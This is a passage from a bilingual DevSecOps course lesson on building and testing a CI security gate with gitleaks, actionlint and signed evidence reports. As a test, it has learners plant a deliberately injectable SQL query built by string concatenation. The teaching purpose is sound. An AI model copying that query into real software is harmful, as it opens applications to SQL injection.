<div class="out">== truoc-phat-hanh-loi.sh
truoc-phat-hanh-loi.sh:3:1: warning: Use 'cd ... || exit' or 'cd ... || return' in case cd fails. [SC2164]
truoc-phat-hanh-loi.sh:3:4: note: Double quote to prevent globbing and word splitting. [SC2086]
exit code: 1
== truoc-phat-hanh.sh
exit code: 0</div>
<div class="pitfall co-tieu-de"><p><strong>Trap — “the linter is quiet about it, so it is fine”.</strong> shellcheck reported the unsafe <code>cd</code> and the missing quotes, but said nothing about the swallowed gate result. On GitHub Actions the same pipe problem exists when a step has no <code>shell:</code> line, because the default on Linux runs <code>bash -e</code> without <code>pipefail</code>: exactly the “<code>set -e</code> only” row above. The reliable test for any gate: <strong>plant a problem and confirm that the release really stops</strong>.</p></div>
<h3>Step 5: the same gate in CI</h3>
<p>Copy <code>02-cong.mjs</code> to <code>security/gate.mjs</code> in a practice repository, with <code>policy.json</code> and <code>advisories.json</code> next to it. The script expects a <code>src/</code> folder and a <code>package-lock.json</code>. Save this workflow as <code>.github/workflows/security-gate.yml</code>.</p>
<pre><code class="language-yaml">name: security-gate
on:
  pull_request:
  push:
    branches: [main]

permissions:
  contents: read

jobs:
  gate:
    runs-on: ubuntu-24.04
    steps:
      - uses: actions/checkout@3d3c42e5aac5ba805825da76410c181273ba90b1 # v7.0.1
        with:
          fetch-depth: 0
          persist-credentials: false
      - uses: actions/setup-node@8fccf151e3ba8038c300f83b40c8fd1e94f9c5ce # v7.2.0
        with:
          node-version: '22'
      - name: Install gitleaks, checksum pinned in this file
        env:
          VERSION: '8.30.1'
          SHA256: '551f6fc83ea457d62a0d98237cbad105af8d557003051f41f3e7ca7b3f2470eb'
        run: |
          file="gitleaks_&#36;{VERSION}_linux_x64.tar.gz"
          curl -sSfLO "https://github.com/gitleaks/gitleaks/releases/download/v&#36;{VERSION}/&#36;{file}"
          echo "&#36;{SHA256}  &#36;{file}" | sha256sum -c -
          mkdir -p "$RUNNER_TEMP/bin"
          tar -xzf "$file" -C "$RUNNER_TEMP/bin" gitleaks
          echo "$RUNNER_TEMP/bin" &gt;&gt; "$GITHUB_PATH"
      - name: Run the gate
        run: node security/gate.mjs .

  release:
    needs: [gate]
    if: github.ref == 'refs/heads/main'
    runs-on: ubuntu-24.04
    steps:
      - run: echo "release happens here, only after the gate is green"</code></pre>
<div class="callout warn"><p>The demo exception ends on 2026-12-31, and CI uses the real date. If you try this later, set <code>expires</code> to a date in the near future, otherwise the old dependency blocks you too.</p></div>
<ul><li><code>permissions: contents: read</code> — the job token may only read code.</li><li>Actions are pinned to a <strong>commit SHA</strong> (the unchangeable id of one commit), with the version in a comment.</li><li><code>fetch-depth: 0</code> downloads full history; without it the secret scan cannot see old commits.</li><li>The gitleaks archive is checked against a checksum (a fingerprint of the file) written <strong>in your repository</strong> before it runs.</li><li><code>needs: [gate]</code> is the wire between the gate and the release.</li></ul>
<p><code>actionlint</code> (a checker for workflow files) was run for real on this file and on two broken copies: one misspells the job name, one deletes the <code>needs</code> line. Make those two copies yourself, as <code>gate-typo.yml</code> and <code>gate-no-needs.yml</code>.</p>
<pre><code class="language-bash">actionlint -no-color -oneline security-gate.yml
echo $?
actionlint -no-color -oneline gate-typo.yml      # needs: [gates]
echo $?
actionlint -no-color -oneline gate-no-needs.yml  # the needs line removed
echo $?</code></pre>
<p>Same as with shellcheck: the <code>== file-name</code> and <code>exit code:</code> lines come from the wrapper script, not from <code>actionlint</code>. When a file has no problem, <code>actionlint</code> prints nothing; <code>echo $?</code> (PowerShell: <code>$LASTEXITCODE</code>) then shows 0.</p>
<div class="out">== security-gate.yml
exit code: 0
== gate-typo.yml
gate-typo.yml:35:3: job "release" needs job "gates" which does not exist in this workflow [job-needs]
exit code: 1
== gate-no-needs.yml
exit code: 0</div>
<p>The typo is caught. The missing line is <strong>not</strong>: a workflow with two unrelated jobs is perfectly valid, they simply run side by side. A small check of your own can express your intention. <code>08-noi-cong.mjs</code> needs <code>npm install js-yaml@4.2.0</code> and the two files in the same folder.</p>
<pre><code class="language-javascript">// Does the release job really WAIT for the gate job? Reads the workflow file itself.
import fs from 'node:fs';
import path from 'node:path';
import { fileURLToPath } from 'node:url';
import yaml from 'js-yaml';

const here = path.dirname(fileURLToPath(import.meta.url));
console.log('MÔ PHỎNG (không phải GitHub Actions thật) — quy tắc "needs" theo docs.github.com/en/actions');
for (const file of ['security-gate.yml', 'gate-no-needs.yml']) {
  const { jobs } = yaml.load(fs.readFileSync(&#96;&#36;{here}/&#36;{file}&#96;, 'utf8'));
  const waitsFor = (name, seen = new Set()) =&gt; {
    for (const n of [jobs[name]?.needs ?? []].flat())
      if (!seen.has(n)) { seen.add(n); waitsFor(n, seen); }
    return seen;
  };
  const ok = waitsFor('release').has('gate');
  console.log(&#96;&#36;{file.padEnd(18)} release waits for gate: &#36;{ok ? 'YES' : 'NO -&gt; a red gate does not stop the release'}&#96;);
}</code></pre>
<div class="out">MÔ PHỎNG (không phải GitHub Actions thật) — quy tắc "needs" theo docs.github.com/en/actions
security-gate.yml  release waits for gate: YES
gate-no-needs.yml  release waits for gate: NO -&gt; a red gate does not stop the release</div>
<p>On cuongthai.com a related surprise happened with releases of the desktop app (19–20/08/2026). The lesson recorded then: GitHub Actions <code>concurrency:</code> only queues runs, it does not block a duplicate. Same habit to take away: verify what a setting really does, do not guess from its name.</p>
<p><strong>Now prove that it blocks.</strong> Use a <strong>separate practice repository</strong> that you can delete, never a real project. Start it fresh: copy only the fixed <code>src/</code> files, <code>package-lock.json</code>, the <code>security/</code> folder and the workflow. Do not push the history of <code>tmp/dso09-labflow</code>. The problem to plant is the string-concatenation SQL line: in <code>src/rooms.js</code>, replace the <code>return</code> line with this one.</p>
<pre><code class="language-javascript">  return db.prepare("SELECT id, name FROM rooms WHERE name = '" + name + "'").all();</code></pre>
<div class="pitfall co-tieu-de"><p><strong>Trap — planting a fake token on GitHub.</strong> It stays in the Git history, and because the gate scans all history it stays red <em>even after you delete the line</em>. The SQL line is checked only in the current files, so fixing it turns the gate green again.</p></div>
<p>There are two different things to prove. On a pull request, <code>release</code> is <em>always</em> skipped because of <code>if: github.ref == &#39;refs/heads/main&#39;</code>, even when the gate is green. So a skipped release there proves nothing; only <code>main</code> can show that the gate holds the release back.</p>
<div class="lz-flow"><div class="lz-step"><span class="lz-k">Test 1</span><span class="lz-t">Pull request with the flaw</span><span class="lz-d"><code>gate</code> is red. This shows the gate sees the flaw. Do not merge.</span></div>
<div class="lz-step"><span class="lz-k">Test 2</span><span class="lz-t">Push the flaw to main</span><span class="lz-d"><code>gate</code> is red and <code>release</code> is skipped. This shows the release waits for the gate.</span></div>
<div class="lz-step"><span class="lz-k">Test 3</span><span class="lz-t">Fix and push to main</span><span class="lz-d"><code>gate</code> is green and <code>release</code> runs. This shows the skip came from the gate.</span></div></div>
<div class="callout warn"><p><strong>Not run in this lesson (the authoring machine has no access to GitHub runners) — on your machine you should see:</strong> the three results above. Do test 2 before adding any branch rule, since a protected <code>main</code> refuses the direct push. <strong>Done when</strong> you have seen all three. Afterwards, to block the merge button too, make <code>gate</code> a required check in the branch rules.</p></div>
<div class="callout ok"><p>↪ Already covered in <a href="/courses/github-actions/learn?lessonSlug=ga-14-1-cong-chat-luong">GitHub Actions 14.1</a>: required checks and why a skipped job counts as success. </p></div>
<p><em>Which security results</em> may block a merge or a release will be taught in <a href="/courses/devsecops/learn?lessonSlug=dso-9-2-cong">lesson 9.2</a>.</p>
<p>If the customer uses GitLab, the same gate looks like this (parsed with js-yaml, not executed). Details will be taught in <a href="/courses/jenkins-gitlab-ci">Jenkins & GitLab CI</a> (being written).</p>
<pre><code class="language-yaml">stages: [gate, release]

security-gate:
  stage: gate
  image: node:22.18.0-bookworm
  variables:
    GIT_DEPTH: "0"
    VERSION: "8.30.1"
    SHA256: "551f6fc83ea457d62a0d98237cbad105af8d557003051f41f3e7ca7b3f2470eb"
  script:
    - file="gitleaks_&#36;{VERSION}_linux_x64.tar.gz"
    - curl -sSfLO "https://github.com/gitleaks/gitleaks/releases/download/v&#36;{VERSION}/&#36;{file}"
    - echo "&#36;{SHA256}  &#36;{file}" | sha256sum -c -
    - tar -xzf "$file" -C /usr/local/bin gitleaks
    - node security/gate.mjs .

release:
  stage: release
  image: node:22.18.0-bookworm
  needs: [security-gate]
  rules:
    - if: $CI_COMMIT_BRANCH == "main"
  script:
    - echo "release happens here"</code></pre>
<div class="callout warn"><p><strong>Not run in this lesson (the authoring machine has no GitLab Runner) — on your machine you should see:</strong> save it as <code>.gitlab-ci.yml</code>; in a practice repository, push the flawed SQL line to <code>main</code>: the job <code>security-gate</code> fails and <code>release</code> does not run; fix it and push again: <code>release</code> runs. On other branches <code>release</code> is never added, so they prove nothing about it.</p></div>
<h3>Step 6: keep evidence, and be able to tell if it was edited</h3>
<p>Customers and auditors do not accept “we did scan it”. They ask for the report of <em>that</em> release. A <strong>digital signature</strong> is a wax seal: made with a private key, checked with the matching public key, broken by any change. <code>06-ky-bao-cao.sh</code>:</p>
<pre><code class="language-bash">#!/bin/sh
# Seal one release "evidence" file with openssl. Demo key, deleted after the run.
set -eu
d=tmp/dso09-bang-chung
rm -rf "$d"
mkdir -p "$d"
printf 'commit=demo123 gate=GREEN date=2026-12-08&#92;n' &gt; "$d/report.txt"
openssl genpkey -algorithm EC -pkeyopt ec_paramgen_curve:P-256 -out "$d/key.pem" 2&gt;/dev/null
openssl pkey -in "$d/key.pem" -pubout -out "$d/pub.pem"
openssl dgst -sha256 -sign "$d/key.pem" -out "$d/report.sig" "$d/report.txt"

echo '--- verify the original report'
openssl dgst -sha256 -verify "$d/pub.pem" -signature "$d/report.sig" "$d/report.txt"

echo '--- someone edits the report'
printf 'commit=demo999 gate=GREEN date=2026-12-08&#92;n' &gt; "$d/report.txt"
openssl dgst -sha256 -verify "$d/pub.pem" -signature "$d/report.sig" "$d/report.txt" 2&gt;/dev/null ||
  echo "exit code: $?"
rm -f "$d/key.pem"</code></pre>
<pre><code class="language-bash">sh 06-ky-bao-cao.sh</code></pre>
<div class="out">--- verify the original report
Verified OK
--- someone edits the report
Verification failure
exit code: 1</div>
<p>This proves the file did not change after signing. It does not prove the scan inside was honest. It also depends on two different keys:</p>
<table><thead><tr><th>Key</th><th>Who may have it</th><th>What goes wrong otherwise</th></tr></thead><tbody><tr><td><strong>Private</strong> key (<code>key.pem</code>)</td><td>Only the signer.</td><td>Whoever gets it can edit the report and sign it again; verification says OK.</td></tr>
<tr><td><strong>Public</strong> key (<code>pub.pem</code>)</td><td>Anyone. But the checker must get it from a separate trusted source.</td><td>If it is taken from the same folder as the report, an attacker can replace all three: report, signature and <code>pub.pem</code>.</td></tr></tbody></table>
<p>In the demo, <code>pub.pem</code> sits next to the report only to keep it short. In real use the checker keeps their own copy, obtained earlier through a channel the person editing reports cannot change. <a href="/courses/devsecops/learn?lessonSlug=dso-7-3-cosign">Lesson 7.3</a> teaches signing without keeping a long-lived key.</p>
<h3>What you need first: check yourself, do not just count courses</h3>
<div class="lz-stack"><div class="lz-layer"><span class="lz-k"><a href="/courses/web-security/learn?lessonSlug=sec-0-8-bat-dau-tai-day">Web security</a></span><span class="lz-v">Can you explain why gluing user input into SQL is dangerous, and show the fix?</span></div>
<div class="lz-layer"><span class="lz-k"><a href="/courses/github-actions/learn?lessonSlug=ga-0-5-bat-dau-tai-day">GitHub Actions</a></span><span class="lz-v">Can you write a workflow with two jobs and say which one waits for which?</span></div>
<div class="lz-layer"><span class="lz-k"><a href="/courses/docker/learn?lessonSlug=dk-0-5-bat-dau-tai-day">Docker</a></span><span class="lz-v">Can you write a Dockerfile and explain image versus container?</span></div>
<div class="lz-layer"><span class="lz-k"><a href="/courses/git">Git</a></span><span class="lz-v">Can you say what remains after you delete a line and commit?</span></div>
<div class="lz-layer"><span class="lz-k"><a href="/courses/testing/learn?lessonSlug=tst-0-8-bat-dau-tai-day">Testing</a></span><span class="lz-v">Can you write a test that fails before the fix and passes after?</span></div></div>
<p>A “not yet” is not a reason to postpone. Go on with chapters 1 and 2, and read the matching course in parallel. Three lessons worth reading early: <a href="/courses/web-security/learn?lessonSlug=sec-7-1-env">where secrets live</a>, <a href="/courses/github-actions/learn?lessonSlug=ga-14-2-bao-mat-chuoi-cung-ung">pipeline supply-chain attacks</a>, <a href="/courses/docker/learn?lessonSlug=dk-6-5-quet-chuoi-cung-ung">image scanning and SBOM</a>.</p>
<h3>The learning path through the chapters</h3>
<div class="lz-map"><div class="lz-node"><span class="lz-badge">1</span><div class="lz-nbody"><div class="lz-ntitle">Section 0 — orientation and lab</div><div class="lz-nsub">This lesson, then <a href="/courses/devsecops/learn?lessonSlug=dso-0-1-lab">lab setup 0.1</a>.</div></div></div>
<div class="lz-node"><span class="lz-badge">2</span><div class="lz-nbody"><div class="lz-ntitle">Chapters 1–2 — the map and secrets</div><div class="lz-nsub">Start at <a href="/courses/devsecops/learn?lessonSlug=dso-1-1-sdlc">1.1</a>. Most useful in an internship’s first weeks.</div></div></div>
<div class="lz-node"><span class="lz-badge">3</span><div class="lz-nbody"><div class="lz-ntitle">Chapters 3–6 — finding flaws</div><div class="lz-nsub">Code, libraries, images and infrastructure files, running application. The AppSec side.</div></div></div>
<div class="lz-node"><span class="lz-badge">4</span><div class="lz-nbody"><div class="lz-ntitle">Chapters 7–9 — trust and rules</div><div class="lz-nsub">SBOM, signing, hardening the pipeline, policy as code. The DevSecOps and platform side.</div></div></div>
<div class="lz-node"><span class="lz-badge">5</span><div class="lz-nbody"><div class="lz-ntitle">Chapters 10–12 — running it and proving it</div><div class="lz-nsub">Fix process and numbers, <a href="/courses/devsecops/learn?lessonSlug=dso-11-1-thiet-ke">capstone project</a>, interviews and certifications.</div></div></div></div>
<p>Short on time before applying? Take 0, 1, 2, then 4, 8 and 12, and return for the rest. The order is a suggestion of this course, not an industry standard.</p>
<p>Boundaries, so you know where not to look here: runtime, cloud and Kubernetes protection will be taught in <a href="/courses/cloud-container-security">Cloud & Container Security</a>; designing against threats will be taught in <a href="/courses/threat-modeling">Threat Modeling</a> (both are still being written).</p>
<h3>How to study: a weekly rhythm you can keep</h3>
<div class="lz-flow"><div class="lz-step"><span class="lz-k">Day A</span><span class="lz-t">Read and retype</span><span class="lz-d">One lesson. Type the code, do not paste it all.</span></div>
<div class="lz-step"><span class="lz-k">Day B</span><span class="lz-t">Break it</span><span class="lz-d">Plant a flaw. Does the check catch it? What slips past?</span></div>
<div class="lz-step"><span class="lz-k">Day C</span><span class="lz-t">Apply to your project</span><span class="lz-d">Add it to your own repository, in warning mode first.</span></div>
<div class="lz-step"><span class="lz-k">Weekend</span><span class="lz-t">Write five lines</span><span class="lz-d">What it catches, what it misses, one decision and why.</span></div></div>
<p>How long will it take? <code>12-lich-hoc.mjs</code> is a rough estimate. The lesson counts come from the table of contents at the time of writing; <strong>1.5 hours per lesson is an assumption</strong>, so change it.</p>
<pre><code class="language-javascript">// Study pace estimate. Every hour figure is an ASSUMPTION — change it to fit you and rerun.
const lessonsPerPart = [5, 6, 7, 7, 7, 6, 6, 7, 8, 5, 6, 6, 5]; // section 0 .. chapter 12, from the table of contents
const hoursPerLesson = 1.5; // assumption: read + retype + take notes
const total = lessonsPerPart.reduce((a, b) =&gt; a + b, 0);
console.log(&#96;lessons: &#36;{total}, assumed hours: &#36;{total * hoursPerLesson}&#96;);
for (const hoursPerWeek of [4, 7, 10])
  console.log(&#96;&#36;{String(hoursPerWeek).padStart(2)} h/week -&gt; &#36;{Math.ceil((total * hoursPerLesson) / hoursPerWeek)} weeks&#96;);</code></pre>
<div class="out">lessons: 81, assumed hours: 121.5
 4 h/week -&gt; 31 weeks
 7 h/week -&gt; 18 weeks
10 h/week -&gt; 13 weeks</div>
<p>Pick the pace you can still keep during exam weeks. Keep one folder <code>evidence/</code> from today: each chapter adds one red run, one green run and your five lines. At the end that folder is your portfolio.</p>
<div class="pitfall co-tieu-de"><p><strong>Trap — collecting tool names.</strong> A CV listing eight scanners you never ran collapses at the first question: “show me one finding and what you did with it”. One tool you ran, tuned and can explain is worth more than a list. Also: only scan or attack systems you own or have written permission to test.</p></div>
<p>For writing the project into a CV, see <a href="/courses/interview-prep/learn?lessonSlug=pv-1-2-du-an-cv">Interview Prep 1.2</a> and <a href="/courses/interview-prep/learn?lessonSlug=pv-1-3-github">Interview Prep 1.3</a>. Certification names you will hear: CompTIA Security+, GitHub Advanced Security, CKS. Check each official page before paying; <a href="/courses/devsecops/learn?lessonSlug=dso-12-1-chung-chi">lesson 12.1</a> goes through them.</p>
<h3>How it is done at a company</h3>
<ul><li><strong>Block little, warn much.</strong> Teams usually start by blocking only serious, new findings, and tighten later.</li><li><strong>Exceptions have an owner and an end date</strong>, approved by someone other than the author.</li><li><strong>Fix deadlines by severity</strong> (often called an SLA). The numbers are set by the team or the customer.</li><li><strong>Customer checklist.</strong> An outsourcing project may have to meet the customer’s security checklist, and evidence for audits such as ISO 27001 or SOC 2 can partly come from the pipeline.</li><li><strong>Pipeline hygiene:</strong> least-privilege token, pinned actions, short-lived credentials instead of stored keys where the platform supports it (<a href="/courses/github-actions/learn?lessonSlug=ga-6-3-oidc">OIDC</a>).</li></ul>
<div class="note-ct"><strong>Intern, week one:</strong> find the pipeline file; list which jobs can block a merge or a release; ask where red results are reported, who owns them and how to request an exception. Do not edit a gate to get your own change through. If it looks wrong, say so with the log attached.</div>
<h3>cuongthai.com today, and when one server plus a script is enough</h3>
<p>Today: images are built on a home machine and pushed to GHCR (GitHub’s image store), the VPS (a rented virtual server) pulls and swaps them, deployment is a script run by hand (<code>deploy-nha.sh</code>), GitHub Actions runs lint and type checks, and secrets sit in an <code>.env</code> file on the VPS. After deploy there is a smoke test (a quick check of core routes) that fails on 404. So there is already one gate, and it checks “does it run”, not “is it safe”.</p>
<p>Reasonable first additions for a one-person project: a secret scan before commit and in CI, and a dependency check, both a few lines each. A central dashboard of findings, formal deadlines and approval chains mostly pay off when several people or a customer are involved. A script on one server is not wrong. A script that releases even when a check is red is.</p>
<h3>What an interviewer may ask</h3>
<h4>Intern/Fresher — The project has no security check at all. What do you add first?</h4><ul><li><strong>Sample answer:</strong> A secret scan, because it is quick to add and a leaked key is directly usable. Run it on history too, in CI, with a plan for what to do on a hit.</li><li><strong>Follow-up “why”:</strong> Why not turn on every scanner at once? Too many findings nobody owns, and the team learns to ignore red.</li><li><strong>Common mistake:</strong> “Install a tool” with no word about who reads the result.</li></ul>
<h4>Intern/Fresher — The gate is red one hour before a release. What do you do?</h4><ul><li><strong>Sample answer:</strong> Read the finding, check whether it is real and reachable, report with evidence to the owner. Fix if small; otherwise ask the person with authority for a time-limited exception.</li><li><strong>Follow-up “why”:</strong> Why not just comment out the check? It removes protection for every later change and leaves no record.</li><li><strong>Common mistake:</strong> Deciding alone to skip it.</li></ul>
<h4>1–2 years — How do DevSecOps, AppSec and platform work differ?</h4><ul><li><strong>Sample answer:</strong> Pipeline checks and rules; the application’s own design and code; the shared path teams build and deploy on. They overlap, and borders depend on the company.</li><li><strong>Follow-up “why”:</strong> Why have a shared platform? A safe default is applied once and reaches every repository.</li><li><strong>Common mistake:</strong> Claiming fixed definitions that hold everywhere.</li></ul>
<h4>3+ years — How do you know the programme is actually working?</h4><ul><li><strong>Sample answer:</strong> Watch trends: how long serious findings take to fix, how many repositories have the gates, how many flaws reach production, how many exceptions are past due. Also test the gates with planted problems.</li><li><strong>Follow-up “why”:</strong> Why is “number of findings” a weak measure? A better scanner raises it while the product gets safer.</li><li><strong>Common mistake:</strong> Equating a green dashboard with safety.</li></ul>
<h3>🧪 Practice (15–20 min)</h3>
<div class="callout ok"><ol><li>In your folder, run <code>00-kiem-nen.mjs</code>, <code>01-tao-du-an.mjs</code>, then <code>02-cong.mjs tmp/dso09-labflow 2026-12-08</code>.</li><li>Run <code>03-sua.mjs</code> and the gate again. Write one sentence: why is the secret still reported?</li><li>Run <code>04-chap-nhan-lich-su.mjs</code>, then set <code>expires</code> in <code>policy.json</code> to <code>2026-01-01</code> and run the gate with the same date argument as before.</li><li>Open a job advertisement for DevOps, DevSecOps or AppSec. Mark each requirement with the chapter that covers it, or “not in this course”.</li><li>Create <code>evidence/week0.md</code>: your project topic (see the list in lesson 0.8), your weekly hours, and one thing you cannot yet do.</li></ol><p><strong>Done when:</strong> you have one output ending in <code>GATE: RED</code> because of the expired exception, and <code>evidence/week0.md</code> exists with all three items.</p></div>
<h3>🗂 Key terms</h3>
<div class="kv-grid"><div class="kv"><span class="k">Security gate</span><span class="v">A check that is allowed to stop the next step.</span></div>
<div class="kv"><span class="k">Exception</span><span class="v">Time-limited, approved permission to let one finding pass.</span></div>
<div class="kv"><span class="k">Exit code</span><span class="v">The number a program returns; 0 means success.</span></div>
<div class="kv"><span class="k">Fingerprint</span><span class="v">An id for one exact finding, used to ignore only that one.</span></div>
<div class="kv"><span class="k">Rotate a secret</span><span class="v">Replace the secret so the old one stops working.</span></div>
<div class="kv"><span class="k">Security champion</span><span class="v">A developer who is the team’s first contact on security.</span></div>
<div class="kv"><span class="k">Platform engineer</span><span class="v">Builds the shared paved road other teams build on.</span></div></div>
<h3>📌 Summary</h3>
<ul><li>The course ends with one showable product: a pipeline with security gates on your own project.</li><li>DevSecOps, AppSec and platform work overlap; read the job description, not the title.</li><li>A gate is real only when a planted problem stops the release.</li><li>Revoke the secret first; ignoring or rewriting history comes after.</li><li>Every exception needs a reason, an approver and an end date.</li><li>Study by retyping, breaking, applying and writing it down, at a pace that survives exam weeks.</li></ul>
<a class="link-card" href="https://owasp.org/www-project-devsecops-guideline/" target="_blank" rel="noopener">
  <span class="lc-ico">🧭</span>
  <span class="lc-body"><span class="lc-title">OWASP DevSecOps Guideline</span><span class="lc-sub">How checks are placed along a pipeline. Read it as a map before chapter 1.</span></span>
</a>
<a class="link-card" href="https://owasp.org/www-project-samm/" target="_blank" rel="noopener">
  <span class="lc-ico">📈</span>
  <span class="lc-body"><span class="lc-title">OWASP SAMM</span><span class="lc-sub">A model of team security maturity; useful to see what work exists beyond tools.</span></span>
</a>
<a class="link-card" href="https://csrc.nist.gov/pubs/sp/800/218/final" target="_blank" rel="noopener">
  <span class="lc-ico">📘</span>
  <span class="lc-body"><span class="lc-title">NIST SP 800-218 (SSDF)</span><span class="lc-sub">The practice list that customer checklists may refer to.</span></span>
</a>
<a class="link-card" href="https://github.com/gitleaks/gitleaks" target="_blank" rel="noopener">
  <span class="lc-ico">🔑</span>
  <span class="lc-body"><span class="lc-title">gitleaks</span><span class="lc-sub">Commands, configuration and the ignore file used in this lesson.</span></span>
</a>
<a class="link-card" href="https://docs.github.com/en/actions/reference/security/secure-use" target="_blank" rel="noopener">
  <span class="lc-ico">🔒</span>
  <span class="lc-body"><span class="lc-title">GitHub Actions — secure use</span><span class="lc-sub">Official guidance on permissions, pinning and untrusted input.</span></span>
</a>
<a class="link-card" href="https://github.com/rhysd/actionlint" target="_blank" rel="noopener">
  <span class="lc-ico">🧰</span>
  <span class="lc-body"><span class="lc-title">actionlint</span><span class="lc-sub">What the workflow checker can detect.</span></span>
</a>
</div>
<div class="ml-vi">
<span class="eyebrow">Chương 0 · Bài 0.9 · Bắt đầu tại đây (2/2)</span>
<h2>Đích của khoá là một thứ bạn chỉ ra được: một đường ống biết nói “không”</h2>
<p class="lead">Công việc nào dùng kiến thức này, học xong bạn dựng được gì, cần nền gì, và học thế nào để không bỏ cuộc? Ngay hôm nay bạn còn chạy được bản thu nhỏ của sản phẩm cuối khoá: nó đỏ, bạn sửa, nó xanh.</p>
<h3>Khi không có kiến thức này: một buổi chiều đi thực tập</h3>
<p>Câu chuyện này là <strong>giả định</strong>, nhưng bước nào cũng là tình huống bạn có thể gặp. Bạn mới vào dự án outsourcing tuần đầu. <strong>Pipeline</strong> (đường ống: chuỗi bước tự động chạy sau khi bạn đẩy mã) đỏ trên pull request (yêu cầu gộp thay đổi) của bạn. Log báo tìm thấy một bí mật.</p>
<div class="lz-flow"><div class="lz-step"><span class="lz-k">14:00</span><span class="lz-t">Xoá dòng đó</span><span class="lz-d">Bạn xoá khoá rồi đẩy lại. Vẫn đỏ: commit cũ vẫn chứa nó.</span></div>
<div class="lz-step"><span class="lz-k">15:00</span><span class="lz-t">Bịt máy quét</span><span class="lz-d">Bạn tìm trên mạng, thêm một dòng bỏ qua. Xanh. Khoá vẫn dùng được.</span></div>
<div class="lz-step"><span class="lz-k">16:00</span><span class="lz-t">Người review hỏi</span><span class="lz-d">“Em thu hồi chưa? Báo ai chưa?” Bạn không trả lời được.</span></div></div>
<p>Không bước nào cần kỹ thuật tấn công cao siêu. Cái thiếu là một ít kiến thức: màu đỏ nghĩa là gì, việc nào làm trước, ai được quyết ngoại lệ. Khoá này rèn đúng những thứ đó. Liên tưởng đời thường: chuông báo cháy kêu, và phản xạ sai là tháo pin chuông.</p>
<p>Trên cuongthai.com từng có bài toán cùng hình dạng, ở chuyện ngoài bảo mật. Ngày 18/08/2026, ảnh backend được dựng bằng nhầm Dockerfile: build xanh, đẩy xanh, tráo xanh, rồi backend khởi động lại vô tận và API trả 502 khoảng bảy phút. Bài học ghi lại khi đó: “build xanh không có nghĩa là ảnh chạy được”. Với khoá này, thêm một vế: build xanh cũng không có nghĩa là an toàn. Xanh chỉ có nghĩa <em>những phép kiểm bạn đã viết</em> đều qua.</p>
<div class="note-ct">Các vụ tấn công (Codecov, xz-utils, tj-actions…) đã kể ở <a href="/courses/devsecops/learn?lessonSlug=dso-0-8-bat-dau-tai-day">bài 0.8</a>; ở đây không kể lại.</div>
<h3>Ba chức danh, và hai vai bạn có thể nhận sớm hơn</h3>
<p>Hãy nghĩ về một toà chung cư. Có người dựng cổng chung và đầu đọc thẻ cho mọi cư dân. Có người đi xem khoá từng căn rồi chỉ cho chủ nhà chỗ yếu. Có người đưa cả quy trình an ninh vào việc vận hành hằng ngày. Đội phần mềm cũng chia việc tương tự. <strong>Tên chức danh và ranh giới mỗi công ty mỗi khác</strong>, nên hãy đọc mô tả công việc chứ đừng đọc mỗi cái tên.</p>
<div class="lz-map"><div class="lz-node"><span class="lz-badge">1</span><div class="lz-nbody"><div class="lz-ntitle">DevSecOps Engineer (kỹ sư DevSecOps)</div><div class="lz-nsub">Đưa các bước kiểm bảo mật vào đường ống và giữ cho chúng dùng được: công cụ nào chạy ở đâu, cái gì chặn, kết quả đi về đâu.</div></div></div>
<div class="lz-node"><span class="lz-badge">2</span><div class="lz-nbody"><div class="lz-ntitle">Application Security Engineer (kỹ sư bảo mật ứng dụng, gọi tắt AppSec)</div><div class="lz-nsub">Nhìn vào bên trong ứng dụng: xem thiết kế và mã, đánh giá một cảnh báo có khai thác được thật không, hướng dẫn lập trình viên sửa.</div></div></div>
<div class="lz-node"><span class="lz-badge">3</span><div class="lz-nbody"><div class="lz-ntitle">Platform Engineer (kỹ sư nền tảng)</div><div class="lz-nsub">Dựng nền tảng nội bộ dùng chung (khuôn mẫu, workflow tái dùng, máy chạy CI, đường deploy) để đội sản phẩm có sẵn mặc định an toàn mà không phải tự nghĩ.</div></div></div>
<div class="lz-node"><span class="lz-badge">4</span><div class="lz-nbody"><div class="lz-ntitle">Intern / Junior DevOps có ý thức bảo mật</div><div class="lz-nsub">Đích thực tế đầu tiên của bạn: đọc được pipeline đỏ, sửa ca đơn giản, báo phần còn lại kèm bằng chứng.</div></div></div>
<div class="lz-node"><span class="lz-badge">5</span><div class="lz-nbody"><div class="lz-ntitle">Security champion (đầu mối bảo mật — không phải chức danh tuyển dụng)</div><div class="lz-nsub">Một lập trình viên trong đội sản phẩm làm đầu mối đầu tiên cho câu hỏi bảo mật. Chi tiết ở <a href="/courses/devsecops/learn?lessonSlug=dso-1-4-champions">bài 1.4</a>.</div></div></div></div>
<p>Nhìn khác biệt trên cùng một cảnh báo: “một thư viện dự án đang dùng có lỗ hổng đã công bố”.</p>
<div class="lz-flow"><div class="lz-step"><span class="lz-k">Platform</span><span class="lz-t">Cung cấp phép kiểm</span><span class="lz-d">Workflow dùng chung đã chạy quét phụ thuộc cho mọi kho mã.</span></div>
<div class="lz-step"><span class="lz-k">DevSecOps</span><span class="lz-t">Đặt luật</span><span class="lz-d">Quyết mức này chặn phát hành, tạo ticket (phiếu việc) có người nhận.</span></div>
<div class="lz-step"><span class="lz-k">AppSec</span><span class="lz-t">Đánh giá rủi ro</span><span class="lz-d">Kiểm hàm lỗi có bị dữ liệu người dùng chạm tới không.</span></div>
<div class="lz-step"><span class="lz-k">Lập trình viên</span><span class="lz-t">Sửa</span><span class="lz-d">Nâng phiên bản, chạy test, quét lại xanh.</span></div></div>
<p>Đội nhỏ thì một người đội cả bốn mũ. Ở dự án riêng, người đó là bạn — đó là cách tốt để tập từng vai. Muốn xem bản đồ nghề, mở <a href="/roadmap/devops">lộ trình DevOps</a> và <a href="/roadmap/cyber-security">lộ trình an ninh mạng</a>.</p>
<h3>Học xong bạn dựng được gì</h3>
<p>Sản phẩm của khoá là một đường ống có cổng bảo mật cho <em>chính dự án của bạn</em>. <strong>Gate</strong> (cổng) là phép kiểm có quyền chặn bước tiếp theo, như cửa soát vé không mở. Phép kiểm chỉ in thông báo là <strong>warning</strong> (cảnh báo), không phải cổng.</p>
<table><thead><tr><th>Ở đâu</th><th>Bạn sẽ dựng được</th><th>Chương</th><th>Bằng chứng chỉ ra được</th></tr></thead><tbody><tr><td>Máy bạn, trước commit</td><td>Kiểm bí mật bằng hook (móc tự chạy)</td><td>2</td><td>Một commit bị từ chối</td></tr>
<tr><td>Pull request</td><td>SAST (đọc mã mà không chạy) và SCA (soát thư viện bên thứ ba)</td><td>3, 4</td><td>Một check đỏ, sửa xong thì xanh</td></tr>
